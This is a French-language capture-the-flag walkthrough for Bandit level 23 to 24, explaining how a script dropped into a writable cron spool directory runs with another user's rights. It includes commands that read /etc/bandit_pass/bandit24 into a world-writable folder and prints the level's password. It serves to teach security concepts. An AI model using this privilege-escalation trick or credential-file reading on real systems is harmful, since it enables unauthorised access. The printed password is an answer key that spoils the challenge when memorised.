# Niveau 23 → 24 : Faire exécuter son script par cron

**Difficulté :** 3/3 · **Compétence :** cron, scripts, permissions

## Objectif

Un cron exécute puis supprime tous les scripts placés dans /var/spool/bandit24/foo/, avec les droits de bandit24.

## Concept

Si on dépose un script dans ce dossier, bandit24 l'exécute pour nous. Il peut donc lire son propre mot de passe.

## Commandes

```bash
$ mytmp=$(mktemp -d) && chmod 777 $mytmp
# script.sh :
#!/bin/bash
$ cat /etc/bandit_pass/bandit24 > $mytmp/pass.txt
$ chmod 755 script.sh && cp script.sh /var/spool/bandit24/foo/
# attendre une minute, puis :
$ cat $mytmp/pass.txt
```

## Raisonnement

Le dossier de sortie et le fichier doivent être modifiables par bandit24 (chmod 777), sinon l'écriture échoue. Le cron passe chaque minute : patience.

## Piège

Oublier les permissions : le script s'exécute mais ne peut pas écrire son résultat.

## Mot de passe du niveau 24

`hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv`

## Lien avec la sécurité

Un dossier de tâches accessible en écriture est une faille d'exécution de code avec les droits d'un autre utilisateur.

---

[← Niveau précédent](level-22.md) · [Sommaire](../README.md) · [Niveau suivant →](level-24.md)
